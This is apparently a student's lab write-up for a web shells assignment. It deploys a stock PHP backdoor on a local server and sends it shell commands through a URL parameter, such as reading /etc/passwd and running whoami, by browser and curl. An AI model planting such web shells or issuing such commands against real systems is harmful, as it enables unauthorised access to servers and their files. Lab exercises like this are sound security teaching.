# Week 7: Assignment 7.1 WebShells
* First setup the web server
```
touch index.html
ls
cp /usr/share/webshells/php/simple-backdoor.php .
```

***

* Starting the PHP web server
```
php -S 127.0.0.1:8090 -t .
cd /week7/webshell
cat simple-backdoor.php
```

### passwd dump
* To do this I entered this into chrome
```
127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd
```

### This can be done in curl too!
```
curl 127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd
```

### Other commands
```
curl 127.0.0.1:8090/simple-backdoor.php?cmd=ifconfig
curl 127.0.0.1:8090/simple-backdoor.php?cmd=whoami
```

* For the script I entered
```
echo "pwd" > myscript.sh
chmod 777 myscript.sh
#This allows privileges for all
./myscript.sh
```